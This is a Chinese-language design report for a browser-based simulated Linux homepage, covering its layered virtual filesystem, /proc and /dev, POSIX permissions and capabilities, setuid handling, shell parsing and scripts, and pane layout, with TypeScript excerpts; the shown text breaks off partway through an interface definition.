# Home Linux —— 设计报告

> 一台跑在浏览器标签页里的 Linux 小机器：`content/` 是硬盘，`packages/core` 是内核与 shell，`packages/web` 是终端显示器，`packages/cli` 是同一台机器的另一个屏幕。没有服务端，因此「后端」被拆成了几个可替换的端口。

当前规模：`packages/core` 58 个 TypeScript 文件，`packages/web` 18 个；**97 个内建命令**；**40 个测试文件 / 251 个用例**；`tsc --noEmit` 与 `vite build` 干净。

---

## 目录

1. [总体结构](#1-总体结构)
2. [文件系统](#2-文件系统)
3. [权限管理](#3-权限管理)
4. [终端](#4-终端)
5. [前端渲染分离](#5-前端渲染分离)
6. [与 Linux 原生的异同](#6-与-linux-原生的异同)
7. [已知边界](#7-已知边界)
8. [最小实现与各层增量](#8-最小实现与各层增量)

---

## 1. 总体结构

```text
content/ ──vite/content.ts──> dist/fs/manifest.json ──load.ts──> Map<path,Node>   image
                                                                                   │
IndexedDB ─────────────────────────────────────────────────────> Map<path,Entry>   local
                                                                                   │
/proc ──────────────────────────────────────────────────────> 读取时生成            synthetic
                                                                                   ▼
                                                                              VirtualFS
                                                                                   │
           终端输入 ──parser──> expand ──> runner ──> commands/*.ts ──> CommandResult
                                                                                   │
                                        ┌──────────────────────────────────────────┤
                                        ▼                                          ▼
                                TermView（DOM）                            persist() → IndexedDB
```

三条依赖规则，都由类型系统保证：

| 规则 | 证据 |
| --- | --- |
| `core` 不 import `web` | `packages/core/package.json` 的 `description` 与 `tsconfig.json` 的 `paths` |
| `core` 不碰 DOM / IndexedDB / localStorage | 全靠端口注入（`Runtime` / `Host` / `Store`） |
| `web` 与 `cli` 共用同一个 `core` | 两者都只 `dependencies: { "@home/core": "*" }` |

三个宿主，三个装配点：

| 宿主 | 文件 | 替换了什么 |
| --- | --- | --- |
| 浏览器 | `packages/web/src/main.ts` | IndexedDB、`localStorage`、Formspree、`TermView` |
| Node CLI | `packages/cli/src/main.ts` | 真实 `content/` 目录、`readline`、内存 mailer |
| 测试 | `packages/core/src/testkit.ts` | 内存镜像 + 内存 mailer + 假 Host |

---

## 2. 文件系统

### 2.1 三种路径，一个查找函数

`VirtualFS` 有三种完全不同的路径来源：

```text
image      构建产物，只读，所有人共享
local      这个浏览器写的，可写，刷新后仍在
synthetic  读取时才生成，不占一个字节（/proc）
```

查找顺序是 `local → image → synthetic`，墓碑截断下层：

```561:575:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/vfs.ts
  private lookup(path: string): { node: Node | null; from: 'local' | 'image' | 'none' } {
    const local = this.local.get(path)
    if (local?.type === 'tomb') return { node: null, from: 'local' }
    if (local) return { node: local, from: 'local' }
    const image = this.image.get(path)
    if (image) return { node: image, from: 'image' }
    return { node: null, from: 'none' }
  }
```

合成层在读取侧参与，写入侧永远拒绝：

```575:592:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/vfs.ts
  /** The node a reader sees, including the synthetic tree that owns no bytes. */
  private visibleFor(user: User, path: string): Node | null {
    const plain = this.visible(path)
    if (plain) return plain
    const synthetic = this.synthetic
    if (!synthetic) return null
    const content = synthetic.file(path, user)
    if (content !== null) {
      return {
        type: 'file',
        content,
        encoding: 'utf8',
        size: byteLength(content),
        mtime: Date.now(),
        mode: 0o444,
```

```137:143:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/vfs.ts
  private refuseSynthetic(path: string) {
    const root = this.synthetic?.root
    if (!root) return
    if (path === root || path.startsWith(`${root}/`)) {
      throw new FsError('EROFS', 'Read-only file system')
    }
  }
```

### 2.2 `/proc`：文件的第三个来源

`/proc` 里没有字节。每次读，内容才被算出来：

```1:12:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/proc.ts
/**
 * `/proc`: the third kind of path.
 *
 * `image` is bytes compiled into the build, `local` is bytes this browser wrote,
 * and `/proc` is bytes that do not exist until someone reads them. A synthetic
 * filesystem answers two questions — which names are in a directory, and what a
 * file says — and the VFS plugs it in beside the other two layers. Nothing is
 * stored, nothing is persisted, and a write is refused, exactly as on Linux.
 */
```

接口只有两个方法，恶意地小：

```28:36:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/proc.ts
export interface Synthetic {
  /** The directory this filesystem owns, such as `/proc`. */
  readonly root: string
  /** Names in a synthetic directory, or null when the path is not one. */
  list(path: string, user: User): string[] | null
  /** Content of a synthetic file, or null when the path is not one. */
  file(path: string, user: User): string | null
}
```

`/proc/self/status` 之所以是「self」，是因为它知道读它的人是谁：

```84:98:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/proc.ts
function status(user: User, source: ProcSource): string {
  const rows = [
    `Name:\t${user.name}`,
    'State:\tR (running)',
    'Tgid:\t1',
    'Pid:\t1',
    `PPid:\t0`,
    `Uid:\t${user.uid}\t${user.uid}\t${user.uid}\t${user.uid}`,
    `Gid:\t${user.gid}\t${user.gid}\t${user.gid}\t${user.gid}`,
    `Groups:\t${user.groups.join(' ')}`,
```

挂载表也是它生成的，于是 `mount`、`df`、`/proc/mounts` 三处说法永远一致：

```18:52:D:/LEARNING_RESOURCE/HomePage/packages/core/src/app/system.ts
export function installProc(rt: Runtime) {
  rt.fs.setSynthetic(
    new ProcFS({
      hostname: rt.site.hostname,
      release: '6.1-home',
      machine: 'x86_64',
      boot: Date.now(),
      procs: () => rt.procs(),
      mounts: () => mountTable(rt),
    }),
  )
  rt.fs.addSynthetic(new DevFS(() => rt.devices.list()))
  // A tmpfs holds nothing across a reboot, and neither does this.
  rt.fs.markEphemeral('/tmp')
}

export function mountTable(rt: Runtime): MountRow[] {
  const rows: MountRow[] = [
    { device: 'content', dir: '/', type: 'overlay', options: 'rw,lowerdir=/image,upperdir=local' },
    { device: 'proc', dir: '/proc', type: 'proc', options: 'ro,nosuid,nodev,noexec' },
    { device: 'tmpfs', dir: '/tmp', type: 'tmpfs', options: 'rw,nosuid,nodev,size=64m' },
  ]
  for (const device of rt.devices.list()) {
    const options = [
      `${device.name}=${device.value}`,
      ...Object.entries(device.options).map(([key, value]) => `${key}=${value}`),
    ]
    rows.push({
      device: `dev${device.name}`,
      dir: `/dev/${device.name}`,
      type: 'devfs',
      options: `rw,${options.join(',')}`,
    })
  }
  return rows
}
```

`mount` 的实际输出：

```text
content on / type overlay (rw,lowerdir=/image,upperdir=local)
proc on /proc type proc (ro,nosuid,nodev,noexec)
tmpfs on /tmp type tmpfs (rw,nosuid,nodev,size=64m)
```

挂上 `style` 以后，同一张表多一行，`mount`、`df` 和 `/proc/mounts` 一起变：

```text
devstyle on /dev/style type devfs (rw,style=terminator)
```

### 2.3 元数据在构建期就定好

静态构建只存字节。所以 mode / uid / gid 在**构建时**算一次，写进 manifest，浏览器只做解包：

```63:90:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/perm.ts
export function buildMetadata(entries: MetaEntry[], read: (path: string) => string | null): Map<string, Meta> {
  const accounts = parsePasswd(read('/etc/passwd') ?? '')
  const groups = parseGroup(read('/etc/group') ?? '')
  const present = new Set(entries.map((entry) => entry.path))
  const meta = new Map<string, Meta>()

  for (const entry of entries) {
    meta.set(entry.path, { mode: shippedMode(entry.path, entry.kind), uid: 'root', gid: 'root' })
  }

  // A home that ships in the tree belongs to its account, not to root.
  for (const home of planHomes(accounts, groups)) {
    if (present.has(home.path)) meta.set(home.path, { mode: home.mode, uid: home.uid, gid: home.gid })
  }

  // An explicit line wins over both defaults, which is how /bin/passwd gets 4755.
  for (const line of parsePerm(read('/etc/perm') ?? '')) {
    if (!present.has(line.path)) continue
    const current = meta.get(line.path) ?? { mode: 0o644, uid: 'root', gid: 'root' }
    meta.set(line.path, {
      mode: line.mode ?? current.mode,
      uid: line.uid,
      gid: line.gid,
    })
  }

  return meta
}
```

构建产物的样子（实测）：

```text
/etc/passwd                file 0644 root:root
/etc/shadow                file 0600 root:root
/bin/passwd                file 4755 root:root    ← /etc/perm
/home/ada                  dir 0700 ada:ada       ← /etc/passwd
/home/owner                dir 0755 owner:staff   ← /etc/perm
/srv/reading-room          dir 0750 root:readers
```

浏览器侧因此不需要再推导所有权，只是把元数据抄进 inode：

```35:45:D:/LEARNING_RESOURCE/HomePage/packages/web/src/content/load.ts
    if (file.type === 'dir') {
      image.set(file.path, dir(file.mode, file.uid, file.gid))
      continue
    }
    const node: FileNode = {
      ...
      mode: file.mode,
      uid: file.uid,
      gid: file.gid,
    }
```

### 2.4 事务：可嵌套，所以 `sudo` 能存在

每条命令一个事务，失败整体回滚：

```138:139:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/runner.ts
  ctx.rt.fs.begin()
  try {
```

事务是**栈**而不是单一锁，因此「命令内部再跑一次 shell」是合法的：

```124:136:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/vfs.ts
  /**
   * Transactions nest. Each `begin` takes a snapshot and each `abort` restores it,
   * so a command that calls the shell again (sudo) cannot overflow a global lock.
   */
  begin() {
    this.stack.push(this.snapshot())
  }
```

### 2.5 会话级路径

`ephemeral` 是一个「刷新即忘」的标记集合，用来实现两件事：未知用户的账户，以及 tmpfs：

```90:95:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/vfs.ts
  isEphemeral(path: string): boolean {
    const value = normalize(path)
    return this.ephemeral.some((prefix) => value === prefix || value.startsWith(`${prefix}/`))
  }
```

`exportLayer()` 会过滤掉它们，所以它们永远进不了 IndexedDB。

### 2.6 会话设备：`/dev` 与挂载表的另一半

`/proc` 回答「这台机器怎么样」，`/dev` 回答「这个会话挂了什么」。两者都是合成树，但 `/dev` 列出的不是字节：它是页面能力（换主题、放声音）的把手。设备状态只有一处，挂在 `Runtime` 上，所有 pane 共享，刷新即忘：

```10:24:D:/LEARNING_RESOURCE/HomePage/packages/core/src/app/devices.ts
export interface AttachedDevice {
  /** The node name: `style`, `speaker`, … */
  name: string
  /** The primary state, such as a theme name or `on`. */
  value: string
  /** Extra fields that ride in the mount options, such as speaker volume. */
  options: Record<string, string>
}

export interface DeviceStore {
  list(): AttachedDevice[]
  get(name: string): AttachedDevice | undefined
  set(name: string, value: string, options?: Record<string, string>): void
  remove(name: string): boolean
}
```

`mount` 不是第二个开关。它只把一条记录写进这张表，然后调用与 `style` 完全相同的那段逻辑：

```333:341:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/commands/system.ts
      if (name === 'style') {
        if (rest.length > 1) return { code: 1, stderr: 'mount: style takes at most one value\n' }
        const result = styleApply(ctx, rest[0] ?? '')
        if (result.code !== 0) return result
        const attached = ctx.rt.devices.get('style')
        // `auto` detaches the device, so there is no row to print.
        return { code: 0, stdout: attached ? `${deviceRow(attached)}\n` : result.stdout }
      }
```

两个入口共用一个 `styleApply`，所以不可能一个切了主题、另一个没进表。`umount style` 就是 `style auto`：把选择交还浏览器，同时删掉那一行。`speaker` 多一个 `volume 0-100`，音量作为挂载选项 `volume=10` 留在表里。

曲目和初始音量都写在 `site` 配置里，页面只读，不猜：

```ts
bgm: '/home/owner/music/long-long-day.mp3'   // '' 表示这台机器没有音乐
speakerVolume: 10                            // 0-100，会话内可改，刷新回到这个数
```

**打开页面和登录都不出声**，这是设计而不是巧合：`<audio>` 只在 `play()` 里创建，`preload='none'`，所以不敲 `mount speaker` 就一个字节都不下载。这条不变量有测试守着——`index`、`ls`、`cat /dev/speaker`、`mount -l` 连跑一遍，假宿主必须一次都没被调用。

`speaker` 播放的是一个**文件**：命令先从 VFS 里读出节点，把它的 `url` 交给页面，页面只负责发声。

```340:365:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/commands/system.ts
        // A bare `mount speaker` plays the configured track; a path plays that file.
        const asked = verb === 'on' ? ctx.rt.site.bgm : verb
        ...
        const path = resolvePath(ctx, asked)
        if (!AUDIO_FILE.test(path)) return { code: 1, stderr: `mount: speaker: ${asked}: not an audio file\n` }
        let src = ''
        try {
          const node = ctx.rt.fs.read(ctx.user, path)
          src = node.url ?? ''
        } catch (err) {
          return { code: 1, stderr: `mount: speaker: ${asked}: ${errorMessage(err)}\n` }
        }
        if (!src) return { code: 1, stderr: `mount: speaker: ${asked}: no data\n` }
        if (!(await audio.play(src))) {
          return { code: 1, stderr: 'mount: speaker: the page refused to start; click this pane first\n' }
        }
        ctx.rt.devices.set('speaker', 'on', { track: basename(path), volume: String(audio.volume()) })
```

因为 URL 来自文件系统，`ls ~/music`、`stat`、`wget` 和扬声器看到的是同一份字节；`site.bgm` 只是默认值，`mount speaker <file>` 可以放任何一份音频。页面端一个 `<audio>` 管整个文档（两个 pane 不能同时唱两首），`preload='none'` 保证不挂载就不下载字节：

```62:70:D:/LEARNING_RESOURCE/HomePage/packages/web/src/ui/audio.ts
  async play(src: string) {
    const audio = node()
    const url = new URL(src, document.baseURI).href
    if (loaded !== url) {
      loaded = url
      audio.src = url
    }
    audio.volume = level / 100
```

`new URL(…, document.baseURI)` 是这里唯一和环境有关的一行：站点放在 `/repo/` 下也能取到 `fs/…`。`play()` 与 2.5 秒的宽限赛跑 —— 冷缓存要先下载 7.7 MB，而 shell 的 `await` 无法被 Ctrl-C 打断，所以超时后照常返回成功，播放继续在后台进行。

初始音量取自 `site.speakerVolume`，并在页面里夹到 0–100，所以 `site.ts` 写错也不会变成静音或爆音：

```ts
function configured(): number {
  const level = site.speakerVolume
  if (!Number.isFinite(level)) return 10
  return Math.min(100, Math.max(0, Math.round(level)))
}

let level = configured()
```

`/dev/null` 是唯一有真实设备语义的节点：读是空，写被丢掉，不落 overlay。VFS 为此给 `Synthetic` 留了一个可选钩子：

```38:38:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/proc.ts
  sink?(path: string): boolean
```

一句话：**文件系统回答「字节在哪」，设备回答「这个会话能做什么」。两者都从同一张挂载表读，所以不会各说各话。**

### 2.7 让命令改到屏幕上的一个元素

主题是值表（§5.5），所以一个元素可以被单独改掉，而不用再写一份样式表。宿主端口多了三个方法，都是可选的：

```ts
export interface HostStyle {
  list(): readonly string[]
  current(): string
  set(name: string): boolean
  auto?: () => string
  /** 当前生效的每一个值：内置表加任何覆盖。 */
  tokens?: () => Record<string, string>
  /** 把这张表盖在当前主题上。返回 false 表示页面拒绝。 */
  apply?: (tokens: Record<string, string>) => boolean
  /** 丢掉覆盖，回到主题文件自己的值。 */
  reset?: () => boolean
}
```

`apply` 在页面里就是一个循环：把每个值写成 `<html>` 上的内联自定义属性。因为值本来就是 CSS 变量，浏览器立刻重绘，不需要重新编译、不需要新的选择器：

```ts
for (const [key, value] of Object.entries(tokens)) {
  root.style.setProperty(key, value)
}
```

于是有了一条完整的回路，全部由文件系统里的文本驱动：

```sh
style get                  # 打印生效的每一个值
style set --bg=#fafafa     # 盖一个值，本会话有效
style dump > mine.theme    # 把眼前的样子写成 .theme
mount style mine.theme     # 再把这份文件穿回去
```

`style dump` 的输出正是 `parseTheme` 接受的格式，所以这个回合是闭合的：页面 → 文本 → 页面。校验只有一处（`core/style/theme.ts` 的 `checkToken`），`style set` 和 `mount style file` 用的是同一条规则，所以一个拼错的名字在到达屏幕之前就被拒绝，并带上行号。

`mount style` 读的是 VFS 里的节点，所以它能挂任何一份 `.theme`：作者自己的、访客在 `vim` 里写的、`scp` 上传的。文件是不可信输入，因此文法封闭、拒绝 `url()`、不写回磁盘——挂载只改变这个 pane 的样子。

一个实现细节值得记下来：`--bg #fafafa` 不行，因为 shell 把以 `#` 开头的词当注释。所以推荐 `--bg=#fafafa`，或者加引号。这不是缺陷，是「`#` 在这个语法里有两个意思」的直接后果，`style set` 的两种写法都接受。

---

## 3. 权限管理

### 3.1 DAC：三类位 + 补充组 + 路径搜索

```8:24:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/policy.ts
/**
 * The POSIX permission check: owner, then a supplementary group, then other.
 * A process holding CAP_DAC_OVERRIDE skips the bits, which is how root gets its
 * power without a special case here.
 */
export function modePermits(
  user: User,
  node: { mode: number; uid: string; gid: string },
  bit: 1 | 2 | 4,
): boolean {
  if (hasCap(user, 'CAP_DAC_OVERRIDE')) return true
  const owner = node.uid === user.name
  const group = !owner && user.groups.includes(node.gid)
  const klass = owner ? node.mode >> 6 : group ? node.mode >> 3 : node.mode
  return (klass & bit) !== 0
}
```

**注意这一行 `hasCap(user, 'CAP_DAC_OVERRIDE')`** —— 它取代了原来的 `user.uid === 0`。整个内核现在没有一处「因为你是 root」的魔法分支。

父目录的 `x`（search）是单独一层，很多玩具 shell 会漏掉：

```513:524:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/vfs.ts
  private assertSearch(user: User, path: string) {
    // CAP_DAC_READ_SEARCH is exactly "read and search without the mode bits".
    if (hasCap(user, 'CAP_DAC_READ_SEARCH') || hasCap(user, 'CAP_DAC_OVERRIDE')) return
    for (const dir of parentChain(path)) {
      if (dir === path) break
      const node = this.visibleFor(user, dir)
      if (!node) throw new FsError('ENOENT', 'No such file or directory')
      if (node.type !== 'dir') throw new FsError('ENOTDIR', 'Not a directory')
      if (!modePermits(user, cred(node), 1)) throw new FsError('EACCES', 'Permission denied')
    }
  }
```

粘滞位只限制删除，不限制创建：

```548:556:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/vfs.ts
    if ((parent.mode & 0o1000) === 0) return
    const node = this.visible(path)
    if (!node) return
    if (node.uid === user.name || parent.uid === user.name) return
    throw new FsError('EACCES', 'Permission denied')
```

### 3.2 capabilities：把 root 拆成八个开关

```1:23:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/caps.ts
/**
 * Linux capabilities, cut down to the ones this kernel actually consults.
 *
 * `uid 0` used to be a single magic branch: "root may do anything". Linux has
 * not worked that way for twenty years. A process carries a set of capabilities,
 * and each privileged operation asks for one of them. An account with uid 0 gets
 * all of them, which is why root still behaves like root; an account with one
 * extra capability gets exactly that one power.
 */
export const CAPABILITIES = [
  'CAP_CHOWN',
  'CAP_DAC_OVERRIDE',
  'CAP_DAC_READ_SEARCH',
  'CAP_FOWNER',
  'CAP_FSETID',
  'CAP_SETGID',
  'CAP_SETUID',
  'CAP_SYS_ADMIN',
] as const
```

每个特权操作只问一个开关：

| 操作 | 需要的 capability | 代码位置 |
| --- | --- | --- |
| 读任意文件 / 穿任意目录 | `CAP_DAC_READ_SEARCH` | `vfs.mayRead` / `assertSearch` |
| 写任意文件 | `CAP_DAC_OVERRIDE` | `policy.modePermits` |
| `chown` | `CAP_CHOWN` | `vfs.chown` |
| `chmod` 别人的文件 | `CAP_FOWNER` | `vfs.chmod` |
| 写文件后保留 setuid | `CAP_FSETID` | `vfs.write` |
| `su` / `sudo` / `passwd <other>` | `CAP_SETUID` | `system.ts` |

「读得到、改不了」是 `CAP_DAC_READ_SEARCH` 与 `CAP_DAC_OVERRIDE` 的分界线：

```266:273:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/vfs.ts
  /**
   * CAP_DAC_READ_SEARCH is "read anything, change nothing": it bypasses the read
   * bit and the directory search bit, but never the write bit. A backup account
   * wants exactly this, which is why it exists as its own capability.
   */
  private mayRead(user: User, node: Node): boolean {
    return modePermits(user, cred(node), 4) || hasCap(user, 'CAP_DAC_READ_SEARCH')
  }
```

非 root 的 capability 来自 `/etc/caps`，与账户一样是内容而不是代码：

```text
# /etc/caps
backup:CAP_DAC_READ_SEARCH
```

于是 `backup` 这个非 root 账户能 `cat /root/README.md`，但 `echo x > /root/README.md` 会失败。这正是「备份账号」在真实系统上的形态。`capsh` 把集合打出来：

```text
$ capsh
Current: uid=0(root)
+cap_chown
+cap_dac_override
+cap_dac_read_search
+cap_fowner
+cap_fsetid
+cap_setgid
+cap_setuid
+cap_sys_admin
```

### 3.3 setuid：exec 时换 euid

执行命令前查 `PATH`，命中 setuid 可执行文件就换身份：

```206:222:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/runner.ts
function execIdentity(ctx: ShellCtx, name: string): User | null {
  for (const dir of (ctx.env.PATH ?? '/bin').split(':').filter(Boolean)) {
    const path = `${dir}/${name}`
    let stat
    try {
      stat = ctx.rt.fs.stat(ctx.user, path)
    } catch {
      continue
    }
    if (stat.type !== 'file') continue
    if ((stat.mode & 0o4000) === 0 || (stat.mode & 0o111) === 0) continue
    if (stat.uid === ctx.user.name) continue
    const owner = lookupUser(ctx.rt.fs, stat.uid)
    if (owner) return owner
  }
  return null
}
```

提升只围绕那一次 `run`，结束立刻还回去：

```177:187:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/runner.ts
    const elevated = execIdentity(ctx, name)
    const previous = ctx.user
    let result
    try {
      if (elevated) ctx.user = elevated
      result = await spec.run(ctx, args.slice(1), stdin)
    } finally {
      if (elevated) ctx.user = previous
    }
```

为此 `ShellCtx` 区分了 `user`（euid）与 `realUser`（ruid），就是 `geteuid` 与 `getuid`：

```67:74:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/context.ts
export interface ShellCtx {
  /** The effective identity. A setuid binary elevates this for one command. */
  user: User
  /** The identity that logged in. `passwd` and `sudo` read this, never `user`. */
  realUser: User
```

写入会清掉 setuid/setgid（除非有 `CAP_FSETID`），和真实内核一致：

```277:283:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/vfs.ts
    // A write by anyone without CAP_FSETID clears setuid and setgid, the way the
    // kernel does: a modified binary must not keep its privilege.
    const inherited = prior
      ? hasCap(user, 'CAP_FSETID')
        ? prior.mode
        : prior.mode & ~0o6000
      : createdMode('file', this.umask)
```

---

## 4. 终端

### 4.1 一行命令的生命周期

```27:42:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/runner.ts
export async function runLine(line: string, ctx: ShellCtx): Promise<CommandResult> {
  const definition = readDefinition(line)
  if (definition) {
    if ('error' in definition) return { code: 2, stderr: `sh: ${definition.error}\n` }
    return define(ctx, definition.name, definition.body)
  }
  ctx.line = line
  ctx.reexec = (next) => runLine(next, ctx)
  let parsed
  try {
    parsed = parse(expandAlias(line, ctx.aliases))
  } catch (err) {
    return { code: 2, stderr: `sh: ${message(err)}\n` }
  }
  if (!parsed.items.length) return { code: 0 }
  return runList(parsed.items, ctx, 0, { left: MAX_SEGMENTS, depthReported: false, limitReported: false })
}
```

`ctx.reexec` 是 `sudo` / `ssh` 的实现基础：它们不是「新开一个 shell」，而是「用另一个 uid 在当前上下文里再跑一行」。

### 4.2 语法：够用就停

支持引号、管道、`; && ||`、`> >> < 2> 2>> &> 2>&1`、glob、`$VAR`、`$1..$9`、别名、单行函数、Tab 补全、历史。**明确拒绝**三样：

```39:39:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/parser.ts
 * Background jobs, command substitution, and subshells are disabled.
```

```88:88:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/parser.ts
      if (this.peek() === '&' && this.source[this.i + 1] !== '>') throw new Error('background jobs are disabled')
```

理由很实在：这三样都要求「再开一个执行上下文」，在没有进程模型的世界里成本远大于收益。

### 4.3 输出协议：终端只认识字段

core 与 UI 之间只有一个结构体：

```54:67:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/context.ts
/** Everything one command line returns. The view decides how to present each field. */
export interface CommandResult {
  code: number
  stdout?: string
  stderr?: string
  /** stdout is a page to read; a host may set it in a proportional face. */
  prose?: boolean
  clear?: boolean
  logout?: boolean
  exitPane?: boolean
  pager?: string
  downloads?: Download[]
  stage?: Stage
}
```

| 字段 | 对应 Linux |
| --- | --- |
| `code` | exit status |
| `stdout` / `stderr` | fd 1 / fd 2（但是字符串，不是流） |
| `logout` / `exitPane` | `SIGHUP` / 退出 |
| `pager` | `less` |
| `stage` | 「打开一个窗口」（vim / md / pdf） |
| `downloads` | 浏览器下载 |
| `prose` | 排版提示，无 Linux 对应 |

**因为 stdout 是字符串而不是流，`sleep` 没有意义。** 一条命令的输出在它返回之后
一次性打印，所以「先打印一行、等半秒、再打印一行」在这个架构里不可能。计时只能
交给渲染层：命令在文本里放一个 OSC 5522 区域，页面决定怎么显现它。这也是为什么
`anim` 和 `banner -a` 能做出动画，而不需要进程、时钟或后台任务。

### 4.4 脚本：一个文件，同一个解释器

批处理不需要新语法，只需要一个把文件的每一行喂给 `runLine` 的循环：

```ts
for (const line of lines) {
  const result = await ctx.reexec(command)
  stdout += result.stdout ?? ''
  stderr += result.stderr ?? ''
}
```

因为走的是同一个入口，脚本和手敲不可能有两种行为——`style`、`mount`、管道、
重定向、别名、函数在脚本里全都能用。

三处不像「随便跑跑」的地方：

- **`sh` 不留下定义。** 真实的 shell 用子进程跑脚本，所以脚本里 `f() {...}`
  不会污染调用者。这里保存并还原 `ctx.functions` 与 `ctx.aliases`，效果相同。
  `source` 反过来：它就是要留下东西，所以那正是「把一份 helper 读进来」的用法。
- **深度有上限。** 一个脚本调自己会停在四层，计数放在 `ctx.env.SH_DEPTH` 而不是
  模块变量里，所以两个 pane 不会互相借额度，`sudo` 内的脚本也照算。
- **位置参数与 `$0`。** `$1..$9`、`$#` 来自参数表；`$0` 是脚本自己的路径
  （`ctx.env.SH_SOURCE`），不是 `sh`。

PATH 上以 `#!` 开头的文件可以直接按名字运行。这不是「执行二进制」，而是
「这个文件声明自己是脚本」：

```ts
const file = ctx.rt.fs.read(ctx.user, path)
if (file.content.startsWith('#!')) return path
```

于是 `/usr/local/bin/tour` 就是 `tour`，而 `/usr/local/bin` 里没有可执行位、
没有 ELF、没有 `fork`——一台没有进程的机器也能有「可执行文件」。

### 4.5 `/etc/profile`：一条新命令都不用加

profile 就是普通命令行，所以只需要一个「逐行执行」的循环：

```14:33:D:/LEARNING_RESOURCE/HomePage/packages/core/src/app/profile.ts
export async function runProfile(ctx: ShellCtx): Promise<string> {
  let output = ''
  for (const path of ['/etc/profile', `${homeDir(ctx.user)}/.profile`]) {
    let text: string
    try {
      const node = ctx.rt.fs.read(ctx.user, path)
      if (node.encoding !== 'utf8') continue
      text = node.content
    } catch {
      continue
    }
    for (const raw of text.split('\n')) {
      const line = raw.trim()
      if (!line || line.startsWith('#')) continue
      const result = await runLine(line, ctx)
      if (result.stdout) output += result.stdout
      if (result.stderr) output += result.stderr
    }
  }
  return output
}
```

因为 `export`、`alias`、函数定义、`umask` 都已存在，`content/etc/profile` 可以是真文件：

```text
umask 022
export EDITOR=vim
export PAGER=less
alias grep='grep -n'
alias df='df -h'
sysinfo() { uname -a; echo; id; echo; mount; }
```

实测 `sysinfo` 输出：

```text
Linux Yujiang Adam Li's Homepage 6.1-home #1 SMP Home

uid=0(root) gid=0(root) groups=0(root)

content on / type overlay (rw,lowerdir=/image,upperdir=local)
proc on /proc type proc (ro,nosuid,nodev,noexec)
tmpfs on /tmp type tmpfs (rw,nosuid,nodev,size=64m)
```

`umask` 是新的，它让 `createdMode` 不再硬编码：

```37:44:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/policy.ts
/**
 * Mode of a new file or directory, from the requested bits and the umask.
 * The default umask is 022, so a directory is 0755 and a file 0644.
 */
export function createdMode(kind: 'file' | 'dir', umask = 0o022): number {
  const wanted = kind === 'dir' ? 0o777 : 0o666
  return wanted & ~umask & 0o777
}
```

### 4.6 显示层与数据层：链接是「屏幕上的东西」
`ls` 输出的每个名字都带一个 OSC 8 超链接，目标是**一条命令**：

```71:77:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/commands/helpers.ts
/**
 * Wrap text in an OSC 8 hyperlink. Nothing is drawn; the target rides along.
 * A `cmd:` target is typed at the prompt when the reader clicks it.
 */
export function link(text: string, command: string): string {
  return `\x1b]8;;cmd:${encodeURIComponent(command)}\x1b\\${text}\x1b]8;;\x1b\\`
}
```

而管道、重定向、读文件时必须剥掉它，否则 `grep` 会看到转义序列：

```19:22:D:/LEARNING_RESOURCE/HomePage/packages/core/src/kernel/text.ts
/** Drop links and motion, keep color. Used for pipes, redirects and file text. */
export function stripLinks(text: string): string {
  return text.replace(OSC_ALL, '')
}
```

这正是真实终端的语义：**转义序列只对 tty 有意义，写进文件就是垃圾字节**。

### 4.7 窗格：一棵布局树

`Mux` 是纯数据，画出什么都不归它管。会话、窗口、布局三层，和 tmux 同构；布局是二叉树，`row` 左右、`col` 上下，每个分支带一个 `ratio`：

```26:30:D:/LEARNING_RESOURCE/HomePage/packages/core/src/mux/mux.ts
export type Layout =
  | { t: 'pane'; id: string }
  | { t: 'row'; a: Layout; b: Layout; ratio: number }
  | { t: 'col'; a: Layout; b: Layout; ratio: number }
```

`ratio` 只影响渲染：浏览器把它翻成 `flex-grow`，于是窗格按比例分享同一个窗口，缩放浏览器时也不会失衡。

`Ctrl-b` 之后 `%` / `"` 分屏，`hjkl` 移动，`Alt+方向` 调整分隔线，`x` 关窗格，`c` / `&` 开关窗口。命令行侧是同一套动作，且是唯一被测试覆盖的那一侧：

```text
tmux list-windows       0: notes* (2 panes)
tmux list-panes         p1* 40 cols / p3
tmux resize-pane -L 10  把分隔线移动 10 列
tmux rename-window      给当前窗口一个名字
tmux select-window -t 1 按序号切换
```

CLI 里 `rt.mux` 是 `null`，于是 `tmux` 诚实地说 `not available`——多路复用是宿主能力，不是内核能力。

---

## 5. 前端渲染分离

### 5.1 三个端口

`core` 从不直接调用平台 API，它只声明三个接口：

```16:29:D:/LEARNING_RESOURCE/HomePage/packages/core/src/app/runtime.ts
export interface Runtime {
  site: SiteConfig
  fs: VirtualFS
  mail: Mailer
  outbox: Outbox
  persist: () => Promise<void>
  procs: () => Proc[]
  mux: SessionHost | null
}
```

```19:40:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/context.ts
/** What a command may ask the terminal for. The UI answers; the shell never draws. */
export interface Host {
  /** null means Ctrl-C. Ctrl-D resolves with the text entered so far, which may be empty. */
  readStdin(): Promise<string | null>
  askSecret(prompt: string): Promise<string | null>
  /** null means the chooser was dismissed. */
  pickFiles(options?: PickOptions): Promise<PickedFile[] | null>
